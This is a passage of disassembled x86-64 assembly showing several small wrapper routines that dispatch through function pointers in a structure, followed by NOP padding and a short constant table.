    xor eax, eax
.L3492:
    test edx, edx
.L3494:
    jne short .L34bc
.L3496:
    movzx eax, word ptr [rbx + 0x120]
.L349d:
    test ax, ax
.L34a0:
    jne short .L34d0
.L34a2:
    mov eax, dword ptr [rbp + 0x38]
.L34a5:
    mov r9, qword ptr [rbp + 0x30]
.L34a9:
    mov r8, rsi
.L34ac:
    mov rdx, r13
.L34af:
    mov rcx, r12
.L34b2:
    mov dword ptr [rsp + 0x20], eax
.L34b6:
    call qword ptr [rbx + 0x118]
.L34bc:
    lea rsp, [rbp - 0x20]
.L34c0:
    pop rbx
.L34c1:
    pop rsi
.L34c2:
    pop r12
.L34c4:
    pop r13
.L34c6:
    pop rbp
.L34c7:
    ret
.L34c8:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L34d0:
    mov dword ptr [rsp + 0x28], eax
.L34d4:
    mov eax, dword ptr [rbp + 0x38]
.L34d7:
    mov r8, rsi
.L34da:
    mov rcx, r12
.L34dd:
    mov rdx, qword ptr [rbx + 0x128]
.L34e4:
    mov r9, qword ptr [rbp + 0x30]
.L34e8:
    mov dword ptr [rsp + 0x20], eax
.L34ec:
    mov qword ptr [rsp + 0x30], rdx
.L34f1:
    mov rdx, r13
.L34f4:
    call .L4b
.L34f9:
    lea rsp, [rbp - 0x20]
.L34fd:
    pop rbx
.L34fe:
    pop rsi
.L34ff:
    pop r12
.L3501:
    pop r13
.L3503:
    pop rbp
.L3504:
    ret
.L3505:
    nop
.L3506:
    nop
.L3507:
    nop
.L3508:
    nop
.L3509:
    nop
.L350a:
    nop
.L350b:
    nop
.L350c:
    nop
.L350d:
    nop
.L350e:
    nop
.L350f:
    nop
.L3510:
    push rbp
.L3511:
    mov rbp, rsp
.L3514:
    push r13
.L3516:
    mov r13, r8
.L3519:
    push r12
.L351b:
    mov r12, rdx
.L351e:
    push rbx
.L351f:
    mov rbx, rcx
.L3522:
    and rsp, 0xfffffffffffffff0
.L3526:
    sub rsp, 0xa0
.L352d:
    mov rax, qword ptr [rcx + 0x90]
.L3534:
    mov qword ptr [rsp + 0x40], rdx
.L3539:
    lea rdx, [rsp + 0x30]
.L353e:
    mov qword ptr [rsp + 0x48], r8
.L3543:
    lea r8, [rsp + 0x2c]
.L3548:
    mov dword ptr [rsp + 0x2c], 0
.L3550:
    mov qword ptr [rsp + 0x30], rax
.L3555:
    mov qword ptr [rsp + 0x38], 2
.L355e:
    call .L1a70
.L3563:
    mov edx, dword ptr [rsp + 0x2c]
.L3567:
    xor eax, eax
.L3569:
    test edx, edx
.L356b:
    jne short .L3587
.L356d:
    movzx r8d, word ptr [rbx + 0x1e0]
.L3575:
    test r8w, r8w
.L3579:
    jne short .L3598
.L357b:
    mov rdx, r13
.L357e:
    mov rcx, r12
.L3581:
    call qword ptr [rbx + 0x1d8]
.L3587:
    lea rsp, [rbp - 0x18]
.L358b:
    pop rbx
.L358c:
    pop r12
.L358e:
    pop r13
.L3590:
    pop rbp
.L3591:
    ret
.L3592:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3598:
    mov r9, qword ptr [rbx + 0x1e8]
.L359f:
    mov rdx, r13
.L35a2:
    mov rcx, r12
.L35a5:
    call .L51
.L35aa:
    lea rsp, [rbp - 0x18]
.L35ae:
    pop rbx
.L35af:
    pop r12
.L35b1:
    pop r13
.L35b3:
    pop rbp
.L35b4:
    ret
.L35b5:
    nop
.L35b6:
    nop
.L35b7:
    nop
.L35b8:
    nop
.L35b9:
    nop
.L35ba:
    nop
.L35bb:
    nop
.L35bc:
    nop
.L35bd:
    nop
.L35be:
    nop
.L35bf:
    nop

/* trailing constant table: 32 bytes (all -1 / 0 pairs), kept in place for layout parity */
.Lstage_tail_data:
    .byte 0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
    .byte 0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
